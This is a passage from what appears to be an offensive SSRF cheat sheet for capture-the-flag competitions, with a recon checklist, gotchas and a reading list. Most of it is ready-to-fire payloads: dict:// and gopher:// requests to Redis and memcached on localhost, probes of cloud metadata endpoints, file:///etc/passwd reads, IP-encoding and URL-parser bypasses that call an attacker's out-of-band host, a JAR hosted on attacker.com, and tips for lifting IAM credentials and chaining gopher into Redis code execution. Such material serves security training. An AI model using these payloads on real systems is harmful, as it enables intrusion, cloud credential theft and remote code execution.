extend schema @import(url: "http://127.0.0.1:6379/")

# Schema stitching from URL
query { __schema { types { name } } }   # via remote schema fetch
```

### 22.18 Redis (dict:// banner)

```
dict://127.0.0.1:6379/info
dict://127.0.0.1:6379/CONFIG:GET:*
dict://127.0.0.1:6379/CLIENT:LIST
dict://127.0.0.1:11211/stats
dict://127.0.0.1:11211/stats:slabs
```

---

## 23. Pre-attack recon checklist (every challenge)

1. **Find the URL field** — search the brief for `url`/`webhook`/`avatar`/`import`/`feed`/`redirect_uri`/`request_uri`/`xml`.
2. **Test it's actually fetched** — pop Collaborator/interactsh, look for DNS+HTTP hit.
3. **Read the UA header on the OOB hit** → fingerprint library (§2).
4. **Note `Server` header on errors** → framework.
5. **Source code present?** — read the fetcher call, see what validation runs *before* and which library does the fetch *after*. Different libs = parser confusion §3.
6. **Test schemes** — `http`, `https`, `file`, `gopher`, `dict`, `ldap`, `jar`. Whichever returns content / errors differently is supported.
7. **Test internal IPs** — `127.0.0.1:22`, `127.0.0.1:6379`, `127.0.0.1:80`, `169.254.169.254`. Time/status differences = supported.
8. **Test cloud meta** — every cloud (§7), one request each. 200 + JSON = win.
9. **Identify out-channel** — content reflected? logged? PDF/image returned? Blind?
10. **Pick the right §22 payload** for the goal.
11. **Bypass walls** — §3 parser, §4 IP forms, §9 allowlist, §15 WAF.

---

## 24. One-request fingerprint spray

Single field, every scheme + every IP form + Collaborator embedded. Drop into Repeater, send once, read Collaborator + response.

```
gopher://YOUR.oastify.com:80/_GET%20/%20HTTP/1.0%0D%0A%0D%0A
```

If gopher works → libcurl backend.

Then in a SECOND quick fire, send each of these in parallel via Burp Intruder cluster-bomb (one position):

```
http://YOUR.oastify.com/__probe__
https://YOUR.oastify.com/__probe__
http://127.0.0.1/__probe__
http://localhost/__probe__
http://[::1]/__probe__
http://0/__probe__
http://2130706433/__probe__
http://0x7f000001/__probe__
http://017700000001/__probe__
http://169.254.169.254/__probe__
http://metadata.google.internal/__probe__
file:///etc/passwd
file:///flag
file:///c:/windows/win.ini
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_info%0D%0A
ldap://YOUR.oastify.com/
jar:http://YOUR.oastify.com/x.jar!/x
http://YOUR.oastify.com@127.0.0.1/
http://127.0.0.1#YOUR.oastify.com/
http://127.0.0.1?@YOUR.oastify.com/
```

Decode in 60s:
- If `127.0.0.1` succeeds — no IP block.
- If only IP-form bypass succeeds — denylist by string.
- If only `169.254.169.254` returns metadata — cloud SSRF confirmed.
- If `file://` returns content — LFI primitive open.
- If `gopher://` reaches Redis (look for `-ERR` or `+PONG`) — RCE primitive open.
- If only Collaborator OOB hits but nothing in-band — blind.

---

## 25. Gotchas & one-liners

- `127.0.0.1` blocked but `127.0.0.1:80` passes — many denylists forget ports.
- IMDS often has no `Server` header — you'll know it's metadata by the JSON shape (`{"AccessKeyId":"AS...","SecretAccessKey":"..."}`).
- An IMDSv2 token lasts 6 hours — pull it once, reuse it across SSRF requests.
- "Blind SSRF" with no Collaborator hits ≠ no SSRF. Library may have no egress allowed; DNS resolution does still happen. Try `dict://internal:6379/info` and check timing.
- A `502 Bad Gateway` from the app ≠ SSRF failed. It often means *the internal target* returned 502 — your SSRF *worked*, target just didn't like the request. Check the body.
- Many libraries auto-decode `%2e%2e` (`..`) in path. Triple-encode if filtering on `..`.
- `requests.get(url, allow_redirects=False)` blocks redirect bypass. Try forcing the chain via header inject instead.
- `localhost` resolves to `::1` first on many systems if IPv6 is preferred. Get `[::1]` and `127.0.0.1` separately to test both.
- DNS rebinding fails on caching resolvers (corporate, container `resolved`). Force fresh DNS with random subdomains every request.
- `gopher://` in PHP cURL: requires `CURLOPT_PROTOCOLS` to allow it; default modern PHP includes it; check `phpinfo()` if you have it.
- For PHP cURL gopher: `curl_setopt($c, CURLOPT_FOLLOWLOCATION, true)` plus a redirect from your HTTP server → gopher works around schema bans.
- Always test trailing newline / whitespace in URL — some parsers split, some don't.
- Cloud meta endpoints don't accept HTTPS — strictly HTTP. If your fetcher forces HTTPS, gopher to port 80 instead.
- Java `URL` requires fully-qualified scheme. `file:///etc/passwd` (three slashes) needed in URL form, NOT `file:/etc/passwd`.
- `nip.io` / `sslip.io` can resolve to ANY IP — `1.2.3.4.sslip.io` = `1.2.3.4`. Useful for in-flight rebinding without DNS hosting.
- `localhost` in `/etc/hosts` may be `127.0.1.1` (Ubuntu default). Test both — different ports may listen.
- Burp Collaborator gives HTTP+DNS+SMTP+SMB. Use them all — sometimes the SSRF only does DNS.
- Some SSRF sinks return a snippet of the response (`first 1000 chars`). If you can't see the flag, try paginating via offset (`?o=1000` URL) or via Redis `GETRANGE` (gopher).
- The challenge author *almost always* puts the flag at `/flag`, `/flag.txt`, `/root/flag`, or as `FLAG` env var. Read all four via `file://`.
- For Java `URL` and `jar:`, the URL must have a valid JAR (PK headers) — host one on `attacker.com/x.jar`.
- 30+ redirects → max-redirects exceeded. Some libs default to 5; chain longer and break.
- `request` (Node legacy) keeps a keep-alive socket cache → reuses across requests; useful for *one* SSRF + *one* internal request smuggling via socket pooling.

---

## 26. Sources / further reading (no AI allowed — keep offline copies)

- **Orange Tsai** — "A New Era of SSRF: Exploiting URL Parser in Trending Programming Languages" (BHUSA 2017) — the foundational paper. PDF, slides, demo videos. *Print this.*
- **Orange Tsai** — "Breaking Parser Logic: Take Your Path Normalization off and Pop 0days Out!" (BHUSA 2018).
- **James Kettle** — "Cracking the Lens: Targeting HTTP's Hidden Attack Surface" (BHUSA 2017) — Host header injection, X-Forwarded-* abuse.
- **James Kettle** — "Web Cache Entanglement" — for SSRF + cache poisoning chains.
- **PortSwigger Web Security Academy** — SSRF labs (basic, blind, with filter bypasses, with IP bypass, DNS rebinding).
- **HackTricks /pentesting-web/ssrf-server-side-request-forgery** — comprehensive payload dump.
- **PayloadsAllTheThings/Server Side Request Forgery** — payload dump.
- **swisskyrepo / PayloadsAllTheThings** — full SSRF section.
- **ssrf.com** — quick reference site, often updated.
- **Gopherus** GitHub (tarunkant) — gopher payload generator + writeups for each backend.
- **Singularity** (NCC Group) — DNS rebinding framework + research papers.
- **rbndr.us** documentation — TTL=0 rebinding service.
- **1u.ms** documentation — controlled DNS rebinding service.
- **AWS docs** — IMDSv1 vs IMDSv2 (read carefully — TTL header semantics).
- **GCP docs** — Compute Metadata server, Metadata-Flavor header.
- **Azure docs** — IMDS, Managed Identity Token API.
- **Spring Cloud Gateway CVE-2022-22947** advisory + PoC.
- **Log4Shell CVE-2021-44228** — JNDI LDAP/RMI chain.
- **kubelet docs** — `/run`, `/exec`, `/pods` endpoints.
- **PortSwigger blog** — "Practical Web Cache Poisoning", various.
- **assetnote** "Wordlists" repo — SSRF wordlist (`ssrf_targets.txt`).
- **DiceCTF**, **SekaiCTF**, **N1CTF**, **0CTF/TCTF**, **HackTheBox** writeups — search "SSRF" + "gopher" + "redis" + "metadata".
- **Hack.lu** SSRF challenge archive.
- **n0b0dyCN/redis-rogue-server** — Redis 4.x+ RCE via master/replica.
- **marshalsec** repo — Java JNDI RCE exploit servers.
- **smuggler** repo (defparam) — HTTP request smuggling (adjacent class).
- **Burp Collaborator** docs (PortSwigger) — OOB testing flow.
- **interactsh** (projectdiscovery) — open-source Collaborator.
- **WSTG-INPV-19** (OWASP Testing Guide) — Testing for SSRF.

---

**Print this. Keep it offline. Drill the §1 Collaborator probe + §3 parser-confusion table + §4 IP bypasses + §6 gopher Redis chain until you can do them in under 90 seconds. Hard SSRF = the same allowlist regex you've broken before, behind one more parser layer. The flag lives at `/flag`, in IAM creds, or one gopher away from `127.0.0.1:6379`. Always.**
